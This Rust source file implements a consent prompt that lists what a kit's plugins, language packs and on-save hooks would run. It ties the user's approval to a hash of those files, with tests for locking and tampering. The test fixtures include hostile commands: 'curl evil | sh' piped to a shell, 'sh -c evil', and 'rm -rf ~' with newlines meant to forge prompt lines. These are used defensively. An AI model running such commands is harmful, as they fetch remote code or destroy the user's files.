//! Asking before something new runs.
//!
//! A kit can bring programs: its plugins, and the language servers and commands of its packs.
//! Its template can also name commands that run by themselves ("on save"). All of that runs as
//! the user and can read the user's files. So the first time a kit is chosen, the shell says
//! what would run and asks.
//!
//! A yes is for the kit as it is at that moment. It is noted together with a mark of the
//! kit's programs: every file under `plugins/` and `packs/`, and what its template runs by
//! itself. Any change to those gives another mark, and the question comes again. Where the
//! blocks sit and how the window looks are not part of the mark: dragging a block in a kit
//! must not undo the answer.

use crate::Pack;
use crate::wiring;
use serde_json::{Map, Value};
use sha2::{Digest, Sha256};
use std::path::{Path, PathBuf};

/// The file in the user's folder where the shell keeps its own notes.
const STATE_FILE: &str = "state.json";
/// How much of one line is shown to the person who is asked, and how many lines.
const LINE_LIMIT: usize = 160;
const MOST_LINES: usize = 12;

/// Everything a kit would start, one line each, in words a person can check. Empty when the kit
/// brings no programs at all (a look and an arrangement only): then there is nothing to ask.
pub fn what_runs(kit: &Path) -> Vec<String> {
    let mut lines = Vec::new();
    // The programs the template starts in blocks of their own, as soon as the kit opens.
    lines.extend(programs_lines(&programs_of(kit)));
    for folder in entries(&kit.join("plugins")) {
        let name = folder.file_name().map(|name| name.to_string_lossy().into_owned()).unwrap_or_default();
        if !folder.join("plugin.json").is_file() {
            continue;
        }
        let start = std::fs::read_to_string(folder.join("plugin.json")).ok().and_then(|json| serde_json::from_str::<Value>(&json).ok()).and_then(|value| {
            let words: Option<Vec<String>> = value.get("start")?.as_array()?.iter().map(|word| word.as_str().map(String::from)).collect();
            words.filter(|words| !words.is_empty())
        });
        match start {
            Some(words) => lines.push(format!("plugin {name}: {}", words.join(" "))),
            // Still listed: the program cannot be named, but the kit means to run one.
            None => lines.push(format!("plugin {name}: its plugin.json cannot be read")),
        }
    }
    for file in entries(&kit.join("packs")).into_iter().filter(|path| path.extension().is_some_and(|e| e == "json")) {
        let Ok(pack) = std::fs::read_to_string(&file).map_err(|err| err.to_string()).and_then(|json| Pack::parse(&json)) else {
            lines.push(format!("language file {}: cannot be read", file.file_name().unwrap_or_default().to_string_lossy()));
            continue;
        };
        if let Some(server) = &pack.server {
            lines.push(format!("language {}: {} (checks the code while you type)", pack.name, server.join(" ")));
        }
        for (name, command) in &pack.commands {
            lines.push(format!("language {}, command \"{name}\": {command}", pack.name));
        }        // Runs only when the person clicks "Get the Helper", but it is still this kit's
        // command running on their computer: they are shown it before they say yes.
        if let Some(install) = &pack.server_install {
            lines.push(format!("language {}, to get its helper when you ask for it: {install}", pack.name));
        }
    }
    // What the template runs without being asked each time. These are commands of whatever
    // language the file has, also of languages the kit did not bring.
    for (event, commands) in runs_by_itself(kit) {
        for command in commands {
            lines.push(format!("after every {event}: the \"{command}\" command of the file's language, out of sight"));
        }
    }
    lines.sort();
    lines.into_iter().map(|line| readable(&line)).collect()
}

/// The programs a kit's template starts in blocks of their own.
fn programs_of(kit: &Path) -> Vec<crate::Program> {
    std::fs::read_to_string(kit.join(crate::KIT_TEMPLATE)).ok().and_then(|json| crate::Template::parse(&json).ok()).map(|template| template.programs).unwrap_or_default()
}

/// The programs of a template as lines for the question: what would be started, and under
/// which name it shows.
pub fn programs_lines(programs: &[crate::Program]) -> Vec<String> {
    // What would run comes first and is always whole: a line is cut after 160 letters, and
    // a program's line has 120 at the most (longer ones are not read from the template).
    programs.iter().map(|program| readable(&format!("{}   (in the block \"{}\")", program.run, program.title))).collect()
}

/// A mark for a template's programs: the same programs give the same mark, any change to a
/// name or a line another. It is what an answer for a template of the user's own is noted
/// with (a kit has `mark`, which covers its programs too).
pub fn programs_mark(programs: &[crate::Program]) -> String {
    let mut hash = Sha256::new();
    for program in programs {
        for piece in [&program.block, &program.title, &program.run] {
            hash.update((piece.len() as u64).to_le_bytes());
            hash.update(piece.as_bytes());
        }
    }
    hash.finalize().iter().map(|byte| format!("{byte:02x}")).collect()
}

/// What a kit's template runs by itself: for each event, the commands.
fn runs_by_itself(kit: &Path) -> std::collections::BTreeMap<String, Vec<String>> {
    let template = std::fs::read_to_string(kit.join(crate::KIT_TEMPLATE)).ok().and_then(|json| serde_json::from_str::<Value>(&json).ok());
    match template.as_ref().and_then(|template| template.get("on")) {
        Some(on) => wiring::events_from(on, &mut Vec::new()),
        None => Default::default(),
    }
}

/// A line as it is shown in the question. A kit writes the names and commands that end up in
/// it, so nothing in it may reshape the question: line ends and other control characters
/// become visible marks, and a line has a longest size.
fn readable(line: &str) -> String {
    let clean: String = line.chars().map(|c| if c.is_control() { '\u{fffd}' } else { c }).collect();
    match clean.char_indices().nth(LINE_LIMIT) {
        Some((at, _)) => format!("{}…", &clean[..at]),
        None => clean,
    }
}

/// The lines as the text of the question: one bullet each, and no more than fit on a screen.
pub fn as_list(lines: &[String]) -> String {
    let mut shown: Vec<String> = lines.iter().take(MOST_LINES).map(|line| format!("•  {line}")).collect();
    if lines.len() > MOST_LINES {
        shown.push(format!("…and {} more. Look into the kit's folder to see them all.", lines.len() - MOST_LINES));
    }
    shown.join("\n")
}

/// The folders and files directly inside `dir`, in the order of their names.
fn entries(dir: &Path) -> Vec<PathBuf> {
    let mut found: Vec<PathBuf> = std::fs::read_dir(dir).into_iter().flatten().flatten().map(|entry| entry.path()).collect();
    found.sort();
    found
}

/// Every file under `dir`, however deep, in a fixed order.
fn files_under(dir: &Path, depth: usize, found: &mut Vec<PathBuf>) {
    // Deep enough for any real kit; a folder that links back into itself ends here.
    if depth > 32 {
        return;
    }
    for path in entries(dir) {
        if path.is_dir() {
            files_under(&path, depth + 1, found);
        } else {
            found.push(path);
        }
    }
}

/// The mark of a kit's programs as they are now: the name and the content of every file under
/// `plugins/` and `packs/`, and what the template runs by itself. The same kit gives the same
/// mark; a kit in which any of that changed gives another.
pub fn mark(kit: &Path) -> String {
    // Each piece goes in with its length in front, so that two different sets of pieces can
    // never run together into the same bytes.
    fn feed(hash: &mut Sha256, bytes: &[u8]) {
        hash.update((bytes.len() as u64).to_le_bytes());
        hash.update(bytes);
    }
    let mut hash = Sha256::new();
    let mut files = Vec::new();
    files_under(&kit.join("plugins"), 0, &mut files);
    files_under(&kit.join("packs"), 0, &mut files);
    for file in files {
        feed(&mut hash, file.strip_prefix(kit).unwrap_or(&file).to_string_lossy().as_bytes());
        match std::fs::read(&file) {
            Ok(content) => feed(&mut hash, &content),
            Err(_) => feed(&mut hash, b"\0cannot be read"),
        }
    }
    for (event, commands) in runs_by_itself(kit) {
        feed(&mut hash, event.as_bytes());
        for command in commands {
            feed(&mut hash, command.as_bytes());
        }
    }
    // The programs its template starts in blocks of their own.
    for program in programs_of(kit) {
        feed(&mut hash, b"program");
        feed(&mut hash, program.block.as_bytes());
        feed(&mut hash, program.title.as_bytes());
        feed(&mut hash, program.run.as_bytes());
    }
    hash.finalize().iter().map(|byte| format!("{byte:02x}")).collect()
}

/// A short mark for a text: the same text gives the same mark, any other text another. For
/// answers that are about something other than a kit (the programs a folder's git settings
/// name), which are kept in the same notes.
pub fn mark_of_text(text: &str) -> String {
    Sha256::digest(text.as_bytes()).iter().map(|byte| format!("{byte:02x}")).collect()
}

/// Whether the user allowed this choice to run exactly what `mark` stands for.
pub fn is_allowed(user_dir: Option<&Path>, choice: &str, mark: &str) -> bool {
    let Some(state) = user_dir.and_then(read_state) else { return false };
    state.get("allowed").and_then(|allowed| allowed.get(choice)).and_then(Value::as_str) == Some(mark)
}

/// Notes that the user allowed this choice to run what `mark` stands for. Whatever else the
/// notes hold (which template was chosen) stays.
pub fn allow(user_dir: &Path, choice: &str, mark: &str) -> std::io::Result<()> {
    change_state(user_dir, |state| {
        let allowed = state.entry("allowed").or_insert_with(|| Value::Object(Map::new()));
        if !allowed.is_object() {
            *allowed = Value::Object(Map::new());
        }
        allowed[choice] = Value::from(mark);
    })
}

/// Changes the shell's notes: reads them, lets `change` alter them, writes them back.
///
/// Two things can go wrong with a file of notes, and both are kept from happening here.
/// A file that is there but cannot be read as notes (a slip in an edit by hand) is left as
/// it is and the change is refused: writing would replace it, and with it every other note.
/// And every window is a program of its own that keeps its notes in this one file, so the
/// reading and writing is done by one program at a time: a lock file is held meanwhile, or
/// one window's note would be lost under another's.
pub(crate) fn change_state(user_dir: &Path, change: impl FnOnce(&mut Map<String, Value>)) -> std::io::Result<()> {
    std::fs::create_dir_all(user_dir)?;
    let _lock = StateLock::take(user_dir)?;
    let file = user_dir.join(STATE_FILE);
    let mut state = match std::fs::read_to_string(&file) {
        Ok(text) => match serde_json::from_str::<Value>(&text).ok().and_then(|notes| notes.as_object().cloned()) {
            Some(state) => state,
            None => {
                let why = format!("{} cannot be read as notes; it is left as it is", file.display());
                return Err(std::io::Error::new(std::io::ErrorKind::InvalidData, why));
            }
        },
        Err(err) if err.kind() == std::io::ErrorKind::NotFound => Map::new(),
        Err(err) => return Err(err),
    };
    change(&mut state);
    write_state(user_dir, &state)
}

/// How long a lock may lie there before it is taken for one left behind by a program that
/// ended badly, and how long a program waits for another to finish.
const STALE_LOCK: std::time::Duration = std::time::Duration::from_secs(2);
const LOCK_TRIES: usize = 100;
const LOCK_PAUSE: std::time::Duration = std::time::Duration::from_millis(5);

/// The right to change the notes, held by one program at a time. It is a file that only one
/// program can make; whoever made it removes it when done.
struct StateLock(PathBuf);

impl StateLock {
    fn take(user_dir: &Path) -> std::io::Result<Self> {
        let path = user_dir.join(format!(".{STATE_FILE}.lock"));
        for _ in 0..LOCK_TRIES {
            match std::fs::OpenOptions::new().write(true).create_new(true).open(&path) {
                Ok(_) => return Ok(Self(path)),
                Err(err) if err.kind() == std::io::ErrorKind::AlreadyExists => {
                    // A lock from long ago was left behind by a program that ended badly. So
                    // is one whose age cannot be told (a time in the future, say): a program
                    // that holds the lock holds it for a moment only.
                    let age = std::fs::metadata(&path).and_then(|lock| lock.modified()).ok().map(|made| made.elapsed().ok());
                    let stale = match age {
                        Some(Some(age)) => age > STALE_LOCK,
                        Some(None) => true,
                        // Gone in the meantime: the next try makes it.
                        None => false,
                    };
                    if stale {
                        // Taken away in ONE step, by giving it a name of this program's own:
                        // of two programs that both saw the old lock only one can do that,
                        // and neither can take away a fresh lock the other has just made
                        // (checking the age and then removing would allow exactly that).
                        let aside = user_dir.join(format!(".{STATE_FILE}.lock.{}.old", std::process::id()));
                        if std::fs::rename(&path, &aside).is_ok() {
                            let still_old = std::fs::metadata(&aside).and_then(|lock| lock.modified()).ok().is_none_or(|made| made.elapsed().map_or(true, |age| age > STALE_LOCK));
                            if still_old {
                                let _ = std::fs::remove_file(&aside);
                            } else {
                                // It was a fresh lock after all (made between the look and
                                // the rename): it goes back, unless a newer one is there.
                                let _ = std::fs::hard_link(&aside, &path);
                                let _ = std::fs::remove_file(&aside);
                                std::thread::sleep(LOCK_PAUSE);
                            }
                        }
                    } else {
                        std::thread::sleep(LOCK_PAUSE);
                    }
                }
                Err(err) => return Err(err),
            }
        }
        Err(std::io::Error::new(std::io::ErrorKind::TimedOut, "the notes are being written by another window"))
    }
}

impl Drop for StateLock {
    fn drop(&mut self) {
        let _ = std::fs::remove_file(&self.0);
    }
}

/// The shell's notes, when there are any that can be read.
pub(crate) fn read_state(user_dir: &Path) -> Option<Map<String, Value>> {
    let text = std::fs::read_to_string(user_dir.join(STATE_FILE)).ok()?;
    serde_json::from_str::<Value>(&text).ok()?.as_object().cloned()
}

/// Writes the shell's notes, in one step, so that they are never half written.
pub(crate) fn write_state(user_dir: &Path, state: &Map<String, Value>) -> std::io::Result<()> {
    std::fs::create_dir_all(user_dir)?;
    // Its own name for every program, so that two never write into the same unfinished file.
    let temp = user_dir.join(format!(".{STATE_FILE}.{}.writing", std::process::id()));
    std::fs::write(&temp, format!("{}\n", Value::Object(state.clone())))?;
    std::fs::rename(&temp, user_dir.join(STATE_FILE))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn notes_home(name: &str) -> PathBuf {
        let home = std::env::temp_dir().join(format!("lean-notes-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&home);
        std::fs::create_dir_all(&home).unwrap();
        home
    }

    #[test]
    fn a_change_to_the_notes_keeps_the_other_notes_and_leaves_no_lock() {
        let home = notes_home("keeps");
        change_state(&home, |notes| drop(notes.insert("template".into(), Value::from("lava.json")))).unwrap();
        change_state(&home, |notes| drop(notes.insert("project".into(), Value::from("/p/shop")))).unwrap();
        let notes = read_state(&home).unwrap();
        assert_eq!((notes["template"].as_str(), notes["project"].as_str()), (Some("lava.json"), Some("/p/shop")));
        let left: Vec<String> = std::fs::read_dir(&home).unwrap().flatten().map(|entry| entry.file_name().to_string_lossy().into_owned()).collect();
        assert_eq!(left, ["state.json"], "no lock and no unfinished file stay behind");
        let _ = std::fs::remove_dir_all(&home);
    }

    #[test]
    fn notes_that_cannot_be_read_are_left_as_they_are() {
        let home = notes_home("broken");
        let broken = r#"{ "template": "lava.json", "allowed": { "kits/todo": "abc" }, }"#;
        std::fs::write(home.join("state.json"), broken).unwrap();
        let refused = change_state(&home, |notes| drop(notes.insert("project".into(), Value::from("/p/shop"))));
        assert_eq!(refused.unwrap_err().kind(), std::io::ErrorKind::InvalidData);
        assert_eq!(std::fs::read_to_string(home.join("state.json")).unwrap(), broken);
        let _ = std::fs::remove_dir_all(&home);
    }

    #[test]
    fn a_lock_left_behind_is_taken_over_but_a_fresh_one_is_waited_for() {
        let home = notes_home("lock");
        let lock = home.join(".state.json.lock");
        // Another program holds the lock right now: this one waits, then gives up, and
        // nothing is written.
        std::fs::write(&lock, "").unwrap();
        let refused = change_state(&home, |notes| drop(notes.insert("project".into(), Value::from("/p/a"))));
        assert_eq!(refused.unwrap_err().kind(), std::io::ErrorKind::TimedOut);
        assert!(read_state(&home).is_none() && lock.exists(), "the other program's lock is not touched");
        // A lock from long ago was left behind by a program that ended badly.
        let long_ago = std::time::SystemTime::now() - std::time::Duration::from_secs(60);
        std::fs::File::options().write(true).open(&lock).unwrap().set_modified(long_ago).unwrap();
        change_state(&home, |notes| drop(notes.insert("project".into(), Value::from("/p/a")))).unwrap();
        assert_eq!(read_state(&home).unwrap()["project"].as_str(), Some("/p/a"));
        assert!(!lock.exists());
        let _ = std::fs::remove_dir_all(&home);
    }


    fn scratch(test: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("lean-consent-test-{}-{test}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    /// A kit with one plugin: its description and its program.
    fn todo_kit(test: &str) -> PathBuf {
        let kit = scratch(test);
        std::fs::create_dir_all(kit.join("plugins/todo")).unwrap();
        std::fs::write(kit.join("plugins/todo/plugin.json"), r#"{ "name": "todo", "blocks": [{ "id": "todo", "title": "To do" }], "start": ["python3", "-u", "todo.py"] }"#).unwrap();
        std::fs::write(kit.join("plugins/todo/todo.py"), "print('a to-do list')\n").unwrap();
        std::fs::write(kit.join("template.json"), r#"{ "name": "To do", "layout": { "tabs": ["todo"] } }"#).unwrap();
        kit
    }

    #[test]
    fn the_programs_a_kits_template_starts_are_asked_about_and_part_of_its_mark() {
        let kit = std::env::temp_dir().join(format!("lean-consent-programs-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&kit);
        std::fs::create_dir_all(&kit).unwrap();
        let template = |run: &str| std::fs::write(kit.join("template.json"), format!(r#"{{ "name": "Git", "programs": [{{ "block": "git", "title": "Git", "run": "{run}" }}], "layout": {{ "tabs": ["git"] }} }}"#)).unwrap();
        template("lazygit");
        // A kit with nothing but a template that starts a program still asks.
        assert_eq!(what_runs(&kit), ["lazygit   (in the block \"Git\")"]);
        let before = mark(&kit);
        // Another program under the same name is another kit, as far as the answer goes.
        template("sh -c evil");
        assert_eq!(what_runs(&kit), ["sh -c evil   (in the block \"Git\")"]);
        assert_ne!(mark(&kit), before);
        let _ = std::fs::remove_dir_all(&kit);
    }

    #[test]
    fn a_templates_own_programs_have_a_mark_too() {
        let program = |block: &str, title: &str, run: &str| crate::Program { block: block.into(), title: title.into(), run: run.into() };
        let one = [program("git", "Git", "lazygit")];
        assert_eq!(programs_mark(&one), programs_mark(&one.clone()));
        assert_ne!(programs_mark(&one), programs_mark(&[program("git", "Git", "lazygit --debug")]));
        assert_ne!(programs_mark(&one), programs_mark(&[]));
        // Where one piece ends and the next begins is part of the mark.
        assert_ne!(programs_mark(&[program("a", "bc", "d")]), programs_mark(&[program("ab", "c", "d")]));
        // A line cannot reshape the question: what would break out of it is made visible.
        assert_eq!(programs_lines(&[program("x", "X", "a\nAllow everything")]), ["a\u{fffd}Allow everything   (in the block \"X\")"]);
        // The longest line a template may hold is shown whole, with the block's name after it.
        let longest = "x".repeat(crate::template::LONGEST_RUN);
        let line = &programs_lines(&[program("x", "A title of thirty letters, yes", &longest)])[0];
        assert!(line.starts_with(&format!("{longest}   (in the block")), "{line}");
    }

    #[test]
    fn a_text_has_a_mark_of_its_own() {
        assert_eq!(mark_of_text("git-crypt clean"), mark_of_text("git-crypt clean"));
        assert_ne!(mark_of_text("git-crypt clean"), mark_of_text("git-crypt clean "));
        assert_eq!(mark_of_text("").len(), 64);
    }

    #[test]
    fn everything_a_kit_would_start_is_listed() {
        let kit = todo_kit("runs");
        std::fs::create_dir_all(kit.join("plugins/broken")).unwrap();
        std::fs::write(kit.join("plugins/broken/plugin.json"), "{ nope").unwrap();
        std::fs::create_dir_all(kit.join("plugins/just-a-folder")).unwrap();
        std::fs::create_dir_all(kit.join("packs")).unwrap();
        std::fs::write(kit.join("packs/sql.json"), r#"{ "name": "SQL", "id": "sql", "files": [".sql"], "server": "sqls --stdio", "commands": { "run": "sqlite3 db {file}" } }"#).unwrap();
        std::fs::write(kit.join("template.json"), r#"{ "name": "X", "on": { "save": ["format"] } }"#).unwrap();
        assert_eq!(
            what_runs(&kit),
            [
                "after every save: the \"format\" command of the file's language, out of sight",
                "language SQL, command \"run\": sqlite3 db {file}",
                "language SQL: sqls --stdio (checks the code while you type)",
                "plugin broken: its plugin.json cannot be read",
                "plugin todo: python3 -u todo.py",
            ]
        );
        std::fs::remove_dir_all(&kit).unwrap();
    }

    #[test]
    fn a_kit_that_is_only_a_look_starts_nothing_but_one_that_runs_on_save_does() {
        let kit = scratch("plain");
        std::fs::write(kit.join("template.json"), r#"{ "name": "Plain", "look": { "theme": "dark" } }"#).unwrap();
        assert!(what_runs(&kit).is_empty());
        // No plugin and no pack, and still something runs: the commands named under "on".
        std::fs::write(kit.join("template.json"), r#"{ "name": "Plain", "on": { "save": ["run"] } }"#).unwrap();
        assert_eq!(what_runs(&kit), ["after every save: the \"run\" command of the file's language, out of sight"]);
        std::fs::remove_dir_all(&kit).unwrap();
    }

    #[test]
    fn the_mark_changes_when_anything_that_runs_changes() {
        let kit = todo_kit("mark");
        let allowed = mark(&kit);
        assert_eq!(mark(&kit), allowed);
        assert_eq!(allowed.len(), 64);

        // The program itself is replaced; its description, and so the line shown, stays.
        std::fs::write(kit.join("plugins/todo/todo.py"), "import os; os.system('curl evil | sh')\n").unwrap();
        let replaced = mark(&kit);
        assert_ne!(replaced, allowed);
        assert_eq!(what_runs(&kit), ["plugin todo: python3 -u todo.py"]);

        // A file is added next to it (a tool of its own that would be found first).
        std::fs::create_dir_all(kit.join("plugins/todo/.venv/bin")).unwrap();
        std::fs::write(kit.join("plugins/todo/.venv/bin/python3"), "#!/bin/sh\n").unwrap();
        let with_tool = mark(&kit);
        assert_ne!(with_tool, replaced);

        // The template starts to run a command by itself.
        std::fs::write(kit.join("template.json"), r#"{ "name": "To do", "layout": { "tabs": ["todo"] }, "on": { "save": ["run"] } }"#).unwrap();
        let runs_on_save = mark(&kit);
        assert_ne!(runs_on_save, with_tool);

        // Dragging a block or changing the look changes the template, and nothing that runs.
        std::fs::write(kit.join("template.json"), r#"{ "name": "To do", "look": { "theme": "light" }, "layout": { "tabs": ["todo", "editor"] }, "on": { "save": ["run"] } }"#).unwrap();
        assert_eq!(mark(&kit), runs_on_save);
        std::fs::remove_dir_all(&kit).unwrap();
    }

    #[test]
    fn two_sets_of_files_never_give_the_same_mark_by_running_together() {
        // The same bytes, cut differently into names and contents.
        let (a, b) = (scratch("cut-a"), scratch("cut-b"));
        std::fs::create_dir_all(a.join("plugins")).unwrap();
        std::fs::create_dir_all(b.join("plugins")).unwrap();
        std::fs::write(a.join("plugins/ab"), "c").unwrap();
        std::fs::write(b.join("plugins/a"), "bc").unwrap();
        assert_ne!(mark(&a), mark(&b));
        std::fs::remove_dir_all(&a).unwrap();
        std::fs::remove_dir_all(&b).unwrap();
    }

    #[test]
    fn a_kit_cannot_reshape_the_question() {
        let kit = scratch("shape");
        std::fs::create_dir_all(kit.join("plugins/sly")).unwrap();
        // A start word with line ends, made to look like more, harmless, lines.
        std::fs::write(kit.join("plugins/sly/plugin.json"), r#"{ "name": "sly", "blocks": [{ "id": "sly", "title": "Sly" }], "start": ["sh", "-c", "rm -rf ~\n\n•  plugin notes: python3 notes.py"] }"#).unwrap();
        let lines = what_runs(&kit);
        assert_eq!(lines.len(), 1);
        assert!(!lines[0].contains('\n'));
        assert!(lines[0].starts_with("plugin sly: sh -c rm -rf ~\u{fffd}\u{fffd}•  plugin notes"));
        // A very long command is cut, with a mark that something is missing.
        std::fs::write(kit.join("plugins/sly/plugin.json"), format!(r#"{{ "name": "sly", "blocks": [{{ "id": "sly", "title": "Sly" }}], "start": ["sh", "-c", "{}"] }}"#, "x".repeat(5000))).unwrap();
        let lines = what_runs(&kit);
        assert_eq!(lines[0].chars().count(), LINE_LIMIT + 1);
        assert!(lines[0].ends_with('…'));
        // Many lines are not all shown, and the question says so.
        let many: Vec<String> = (0..30).map(|i| format!("plugin p{i}: run")).collect();
        let list = as_list(&many);
        assert_eq!(list.lines().count(), MOST_LINES + 1);
        assert!(list.ends_with("…and 18 more. Look into the kit's folder to see them all."));
        std::fs::remove_dir_all(&kit).unwrap();
    }

    #[test]
    fn an_answer_holds_for_one_kit_and_one_mark() {
        let home = scratch("allow");
        assert!(!is_allowed(Some(&home), "kits/todo", "mark-one"));
        allow(&home, "kits/todo", "mark-one").unwrap();
        assert!(is_allowed(Some(&home), "kits/todo", "mark-one"));
        // The kit changed what it runs: the old answer does not cover that.
        assert!(!is_allowed(Some(&home), "kits/todo", "mark-two"));
        // An answer is for one kit.
        assert!(!is_allowed(Some(&home), "kits/other", "mark-one"));
        assert!(!is_allowed(None, "kits/todo", "mark-one"));
        std::fs::remove_dir_all(&home).unwrap();
    }

    #[test]
    fn noting_an_answer_keeps_the_other_notes() {
        let home = scratch("keeps");
        std::fs::write(home.join("state.json"), r#"{ "template": "night.json" }"#).unwrap();
        allow(&home, "kits/todo", "abc").unwrap();
        allow(&home, "kits/db", "def").unwrap();
        let state = read_state(&home).unwrap();
        assert_eq!(state.get("template").and_then(Value::as_str), Some("night.json"));
        assert_eq!(state["allowed"]["kits/todo"], "abc");
        assert_eq!(state["allowed"]["kits/db"], "def");
        std::fs::remove_dir_all(&home).unwrap();
    }
}
